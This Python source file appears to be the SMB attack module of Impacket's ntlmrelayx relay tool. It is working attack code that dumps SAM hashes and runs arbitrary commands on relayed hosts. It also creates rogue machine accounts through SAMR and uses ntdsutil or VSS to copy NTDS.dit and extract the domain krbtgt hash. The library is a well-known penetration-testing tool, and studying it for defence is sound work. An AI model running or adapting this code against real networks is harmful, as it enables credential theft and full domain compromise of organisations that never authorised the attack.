# Impacket - Collection of Python classes for working with network protocols.
#
# Copyright Fortra, LLC and its affiliated companies 
#
# All rights reserved.
#
# This software is provided under a slightly modified version
# of the Apache Software License. See the accompanying LICENSE file
# for more information.
#
# Description:
#   SMB Attack Class
#   Defines a base class for all attacks + loads all available modules
#
# Authors:
#   Alberto Solino (@agsolino)
#   Dirk-jan Mollema (@_dirkjan) / Fox-IT (https://www.fox-it.com)
#
from impacket import LOG
from impacket.dcerpc.v5 import tsch, icpr
from impacket.dcerpc.v5.transport import SMBTransport, DCERPCTransport
from impacket.examples.ntlmrelayx.attacks import ProtocolAttack
from impacket.examples.ntlmrelayx.attacks.rpcattack import ICPRRPCAttack, RPCAttack
from impacket.examples.ntlmrelayx.utils.tcpshell import TcpShell
from impacket import smb3, smb
from impacket.examples import serviceinstall
from impacket.smbconnection import SMBConnection
from impacket.examples.smbclient import MiniImpacketShell
from impacket.dcerpc.v5.rpcrt import DCERPCException
from impacket.dcerpc.v5 import samr
from impacket.examples.secretsdump import NTDSHashes, LocalOperations
import random
import string
import tempfile
import shutil
import os
import time
import threading

# Global state for coordinating NTDS dumps across multiple relay connections
_ntds_lock = threading.Lock()
_ntds_completed = {}  # hostname -> True (success) / False (failed but terminal)
_ntds_in_progress = set()  # hostnames currently being dumped

def _should_dump_ntds(hostname):
    """
    Check if NTDS dump should proceed for this host.
    Thread-safe check to prevent duplicate dumps from multiple relay connections.

    Returns:
        tuple: (should_dump: bool, reason: str)
    """
    hostname = hostname.lower()
    with _ntds_lock:
        if hostname in _ntds_completed:
            if _ntds_completed[hostname]:
                return False, "already successfully dumped"
            else:
                # Previous attempt failed, allow retry
                LOG.debug("Previous NTDS dump failed for %s, allowing retry", hostname)
                _ntds_in_progress.add(hostname)
                return True, "retrying after previous failure"
        elif hostname in _ntds_in_progress:
            return False, "dump in progress by another connection"
        else:
            _ntds_in_progress.add(hostname)
            return True, "starting new dump"

def _mark_ntds_complete(hostname, success):
    """
    Mark NTDS dump as completed.

    Args:
        hostname: Target hostname
        success: True if dump succeeded, False if failed terminally
    """
    hostname = hostname.lower()
    with _ntds_lock:
        _ntds_completed[hostname] = success
        _ntds_in_progress.discard(hostname)

def _mark_ntds_failed(hostname):
    """
    Mark NTDS dump as failed (allows retry by other connections).
    Only removes from in-progress, doesn't mark as completed.
    """
    hostname = hostname.lower()
    with _ntds_lock:
        _ntds_in_progress.discard(hostname)

PROTOCOL_ATTACK_CLASS = "SMBAttack"

class SMBAttack(ProtocolAttack):
    """
    This is the SMB default attack class.
    It will either dump the hashes from the remote target, or open an interactive
    shell if the -i option is specified.
    """
    PLUGIN_NAMES = ["SMB"]
    def __init__(self, config, SMBClient, username, target=None, relay_client=None):
        ProtocolAttack.__init__(self, config, SMBClient, username, target, relay_client)
        if isinstance(SMBClient, smb.SMB) or isinstance(SMBClient, smb3.SMB3):
            self.__SMBConnection = SMBConnection(existingConnection=SMBClient)
        else:
            self.__SMBConnection = SMBClient
        self.__answerTMP = bytearray()

        self.rpc_attack_mode = self.config.rpc_attack
        if self.rpc_attack_mode is not None:
            if self.rpc_attack_mode == "TSCH":
                self.pipename = r"\atsvc"
                self.uuid = tsch.MSRPC_UUID_TSCHS
            elif self.rpc_attack_mode == "ICPR":
                self.pipename = r"\cert"
                self.uuid = icpr.MSRPC_UUID_ICPR
            else:
                raise(NotImplementedError())
            LOG.info("Creating Transport")
            rpctransport = SMBTransport(self.__SMBConnection.getRemoteHost(), 445, filename=self.pipename, smb_connection=self.__SMBConnection)
            dce = rpctransport.get_dce_rpc()
            LOG.info("Connecting to RPC named pipe %s" % self.pipename)
            dce.connect()
            dce.bind(self.uuid)
            self.rpc_attack = RPCAttack(config, dce, username)
            self.rpc_attack.endpoint = self.rpc_attack_mode
            return
        
        if self.config.interactive:
            #Launch locally listening interactive shell
            self.tcpshell = TcpShell()
        else:
            self.tcpshell = None
            if self.config.exeFile is not None:
                self.installService = serviceinstall.ServiceInstall(SMBClient, self.config.exeFile)

    def __answer(self, data):
        self.__answerTMP += data

    def run(self):
        # Here PUT YOUR CODE!
        if self.rpc_attack_mode is not None:
            LOG.info("Running RPC attack %s" % self.rpc_attack_mode)
            self.rpc_attack.run()
            return

        if self.tcpshell is not None:
            LOG.info('Started interactive SMB client shell via TCP on 127.0.0.1:%d' % self.tcpshell.port)
            #Start listening and launch interactive shell
            self.tcpshell.listen()
            self.shell = MiniImpacketShell(self.__SMBConnection, self.tcpshell)
            self.shell.cmdloop()
            return
        if self.config.exeFile is not None:
            result = self.installService.install()
            if result is True:
                LOG.info("Service Installed.. CONNECT!")
                self.installService.uninstall()
        else:

            if (self.config.addComputerSMB is not None):
                from impacket.examples.secretsdump import RemoteOperations
                try:
                    # We have to add some flags just in case the original client did not
                    # Why? needed for avoiding INVALID_PARAMETER
                    if  self.__SMBConnection.getDialect() == smb.SMB_DIALECT:
                        flags1, flags2 = self.__SMBConnection.getSMBServer().get_flags()
                        flags2 |= smb.SMB.FLAGS2_LONG_NAMES
                        self.__SMBConnection.getSMBServer().set_flags(flags2=flags2)

                    remoteOps  = RemoteOperations(self.__SMBConnection, False)
                    remoteOps.connectSamr(remoteOps.getMachineNameAndDomain()[1])
                except Exception as e:
                    if "rpc_s_access_denied" in str(e): # user doesn't have correct privileges
                        LOG.info("SAMR access denied")
                    LOG.error(str(e))
                    return

                LOG.info("Machine account addition via SMB")
                try:
                    LOG.info("Target domain SID: " + remoteOps.getDomainSid())

                    if not self.config.addComputerSMB:
                        computerName = (''.join(random.choice(string.ascii_letters) for _ in range(8)) + '$').upper()
                    else:
                        computerName = self.config.addComputerSMB[0]

                    createUser = samr.hSamrCreateUser2InDomain(remoteOps.getSamr(), remoteOps.getDomainHandle(), computerName, samr.USER_WORKSTATION_TRUST_ACCOUNT, samr.USER_FORCE_PASSWORD_CHANGE)

                    # Account password setup. In the NTLM relay situation it is not possible to use 'hSamrSetPasswordInternal4New()' because an error for "STATUS_WRONG_PASSWORD" is raised
                    # For the moment, I'm not sure why this error is raised even with the "USER_FORCE_PASSWORD_CHANGE" access mask during a relay. Probably an encryption issue
                    # However, with 'hSamrChangePasswordUser()' it seems to work by specifying the "old HashNT" which is the default "blank" password hash
                    if (not self.config.addComputerSMB or len(self.config.addComputerSMB) < 2):
                        newPassword = ''.join(random.choice(string.ascii_letters + string.digits + '.,;:!$-_+/*(){}#@<>^') for _ in range(15))
                    else:
                        newPassword = self.config.addComputerSMB[1]
                    try:
                        userHandle = createUser['UserHandle']
                        samr.hSamrChangePasswordUser(remoteOps.getSamr(), userHandle, oldPassword='', newPassword=newPassword, oldPwdHashNT="31d6cfe0d16ae931b73c59d7e0c089c0",
                                                    newPwdHashLM='', newPwdHashNT='')
                    except Exception as e:
                        LOG.error("Error with password setup:\n" + str(e))

                    # Still from addComputer.py
                    checkForUser = samr.hSamrLookupNamesInDomain(remoteOps.getSamr(), remoteOps.getDomainHandle(), [computerName])
                    userRID = checkForUser['RelativeIds']['Element'][0]
                    openUser = samr.hSamrOpenUser(remoteOps.getSamr(), remoteOps.getDomainHandle(), samr.MAXIMUM_ALLOWED, userRID)
                    userHandle = openUser['UserHandle']
                    req = samr.SAMPR_USER_INFO_BUFFER()
                    req['tag'] = samr.USER_INFORMATION_CLASS.UserControlInformation
                    req['Control']['UserAccountControl'] = samr.USER_WORKSTATION_TRUST_ACCOUNT
                    samr.hSamrSetInformationUser2(remoteOps.getSamr(), userHandle, req)
                    LOG.info("Successfully added machine account %s with password %s" % (computerName, newPassword))
                except Exception as e:
                    LOG.error(str(e))

            else:
                from impacket.examples.secretsdump import RemoteOperations, SAMHashes
                from impacket.examples.ntlmrelayx.utils.enum import EnumLocalAdmins
                samHashes = None
                try:
                    # We have to add some flags just in case the original client did not
                    # Why? needed for avoiding INVALID_PARAMETER
                    if  self.__SMBConnection.getDialect() == smb.SMB_DIALECT:
                        flags1, flags2 = self.__SMBConnection.getSMBServer().get_flags()
                        flags2 |= smb.SMB.FLAGS2_LONG_NAMES
                        self.__SMBConnection.getSMBServer().set_flags(flags2=flags2)

                    remoteOps  = RemoteOperations(self.__SMBConnection, False)
                    remoteOps.enableRegistry()
                except Exception as e:
                    if "rpc_s_access_denied" in str(e): # user doesn't have correct privileges
                        if self.config.enumLocalAdmins:
                            LOG.info("Relayed user doesn't have admin on {}. Attempting to enumerate users who do...".format(self.__SMBConnection.getRemoteHost().encode(self.config.encoding)))
                            enumLocalAdmins = EnumLocalAdmins(self.__SMBConnection)
                            try:
                                localAdminSids, localAdminNames = enumLocalAdmins.getLocalAdmins()
                                LOG.info("Host {} has the following local admins (hint: try relaying one of them here...)".format(self.__SMBConnection.getRemoteHost().encode(self.config.encoding)))
                                for name in localAdminNames:
                                    LOG.info("Host {} local admin member: {} ".format(self.__SMBConnection.getRemoteHost().encode(self.config.encoding), name))
                            except DCERPCException:
                                LOG.info("SAMR access denied")
                            return
                    # Something else went wrong. aborting
                    LOG.error(str(e))
                    return

                try:
                    if self.config.command is not None:
                        remoteOps._RemoteOperations__executeRemote(self.config.command)
                        LOG.info("Executed specified command on host: %s", self.__SMBConnection.getRemoteHost())
                        self.__SMBConnection.getFile('ADMIN$', 'Temp\\__output', self.__answer)
                        self.__SMBConnection.deleteFile('ADMIN$', 'Temp\\__output')
                        print(self.__answerTMP.decode(self.config.encoding, 'replace'))
                    else:
                        bootKey = remoteOps.getBootKey()
                        remoteOps._RemoteOperations__serviceDeleted = True
                        samFileName = remoteOps.saveSAM()
                        samHashes = SAMHashes(samFileName, bootKey, isRemote = True)
                        samHashes.dump()
                        samHashes.export(self.__SMBConnection.getRemoteHost()+'_samhashes')
                        LOG.info("Done dumping SAM hashes for host: %s", self.__SMBConnection.getRemoteHost())

                        # Attempt to dump krbtgt hash from NTDS using ntdsutil method
                        # Check if we should proceed (prevent duplicate dumps from multiple connections)
                        target_host = self.__SMBConnection.getRemoteHost()
                        should_dump, reason = _should_dump_ntds(target_host)

                        if not should_dump:
                            LOG.info("Skipping NTDS dump for %s: %s", target_host, reason)
                        else:
                            LOG.info("Proceeding with NTDS dump for %s: %s", target_host, reason)
                            try:
                                # Generate unique dump location (prevents collisions even if run simultaneously)
                                dump_location = "{}_{}_{}".format(
                                    int(time.time()),
                                    random.randint(1000, 9999),
                                    os.getpid() % 10000
                                )
                                tmp_dir = "C:\\Windows\\Temp\\"
                                tmp_share = "Temp"

                                # Execute ntdsutil command
                                command = f'powershell "ntdsutil.exe \'ac i ntds\' \'ifm\' \'create full {tmp_dir}{dump_location}\' q q"'
                                LOG.info("Dumping NTDS with ntdsutil.exe to %s%s", tmp_dir, dump_location)

                                # Execute command via RemoteOperations
                                remoteOps._RemoteOperations__executeRemote(command)

                                # Wait for ntdsutil to complete (it's slow)
                                time.sleep(15)

                                # Get command output
                                self.__answerTMP = bytearray()
                                self.__SMBConnection.getFile('ADMIN$', 'Temp\\__output', self.__answer)
                                self.__SMBConnection.deleteFile('ADMIN$', 'Temp\\__output')
                                output = self.__answerTMP.decode('utf-8', 'replace')

                                if "success" not in output.lower():
                                    raise Exception(f"ntdsutil command did not report success: {output}")

                                LOG.info("NTDS.dit dumped successfully with ntdsutil, downloading files...")

                                # Create local temp directory
                                local_dump_dir = tempfile.mkdtemp()
                                os.makedirs(os.path.join(local_dump_dir, "Active Directory"), exist_ok=True)
                                os.makedirs(os.path.join(local_dump_dir, "registry"), exist_ok=True)

                                # Download ntds.dit
                                LOG.info("Downloading ntds.dit...")
                                with open(os.path.join(local_dump_dir, "Active Directory", "ntds.dit"), "wb") as f:
                                    self.__SMBConnection.getFile(
                                        'ADMIN$',
                                        f"{tmp_share}\\{dump_location}\\Active Directory\\ntds.dit",
                                        f.write
                                    )

                                # Download SYSTEM hive
                                LOG.info("Downloading SYSTEM hive...")
                                with open(os.path.join(local_dump_dir, "registry", "SYSTEM"), "wb") as f:
                                    self.__SMBConnection.getFile(
                                        'ADMIN$',
                                        f"{tmp_share}\\{dump_location}\\registry\\SYSTEM",
                                        f.write
                                    )

                                LOG.info("Files downloaded, extracting krbtgt hash...")

                                # Parse locally using LocalOperations
                                localOps = LocalOperations(os.path.join(local_dump_dir, "registry", "SYSTEM"))
                                bootKey_local = localOps.getBootKey()

                                # Create NTDSHashes object with local files
                                ntdsHashes = NTDSHashes(
                                    os.path.join(local_dump_dir, "Active Directory", "ntds.dit"),
                                    bootKey_local,
                                    isRemote=False,
                                    history=False,
                                    noLMHash=True,
                                    remoteOps=None,
                                    useVSSMethod=True,
                                    justNTLM=True,
                                    pwdLastSet=False,
                                    resumeSession=None,
                                    outputFileName=self.__SMBConnection.getRemoteHost()+'_krbtgt',
                                    justUser='krbtgt',
                                    printUserStatus=False
                                )
                                ntdsHashes.dump()
                                LOG.info("Successfully dumped krbtgt hash using ntdsutil method for host: %s", self.__SMBConnection.getRemoteHost())
                                ntdsHashes.finish()

                                # Mark NTDS dump as successfully completed
                                _mark_ntds_complete(target_host, True)

                                # Cleanup local temp directory (only after successful completion)
                                try:
                                    shutil.rmtree(local_dump_dir)
                                    LOG.debug("Cleaned up local temp directory")
                                except Exception as local_cleanup_error:
                                    LOG.warning("Failed to cleanup local temp directory: %s", str(local_cleanup_error))

                                # Cleanup remote directory (only after successful completion)
                                try:
                                    cleanup_cmd = f'rmdir /s /q {tmp_dir}{dump_location}'
                                    remoteOps._RemoteOperations__executeRemote(cleanup_cmd)
                                    time.sleep(2)
                                    # Try to delete the output file
                                    try:
                                        self.__SMBConnection.deleteFile('ADMIN$', 'Temp\\__output')
                                    except:
                                        pass
                                    LOG.info("Cleaned up remote dump directory")
                                except Exception as remote_cleanup_error:
                                    LOG.warning("Failed to cleanup remote directory: %s", str(remote_cleanup_error))

                            except Exception as ntdsutil_error:
                                LOG.info("ntdsutil method failed (%s), trying VSS method as fallback...", str(ntdsutil_error))
                                # Try VSS method as fallback (only requires local admin)
                                try:
                                    NTDSFileName = remoteOps.saveNTDS()
                                    LOG.info("NTDS.dit saved using VSS method, extracting krbtgt hash...")
                                    ntdsHashes = NTDSHashes(
                                        NTDSFileName,
                                        bootKey,
                                        isRemote=True,
                                        history=False,
                                        noLMHash=True,
                                        remoteOps=remoteOps,
                                        useVSSMethod=True,
                                        justNTLM=True,
                                        pwdLastSet=False,
                                        resumeSession=None,
                                        outputFileName=self.__SMBConnection.getRemoteHost()+'_krbtgt',
                                        justUser='krbtgt',
                                        printUserStatus=False
                                    )
                                    ntdsHashes.dump()
                                    LOG.info("Successfully dumped krbtgt hash using VSS method for host: %s", self.__SMBConnection.getRemoteHost())
                                    ntdsHashes.finish()

                                    # Mark NTDS dump as successfully completed via VSS
                                    _mark_ntds_complete(target_host, True)

                                except Exception as vss_error:
                                    LOG.error("Failed to dump krbtgt from NTDS (both ntdsutil and VSS methods failed). ntdsutil: %s, VSS: %s",
                                             str(ntdsutil_error), str(vss_error))
                                    # Mark as failed so other connections can retry
                                    _mark_ntds_failed(target_host)

                except Exception as e:
                    LOG.error(str(e))
                finally:
                    if samHashes is not None:
                        samHashes.finish()
                    if remoteOps is not None:
                        remoteOps.finish()
                
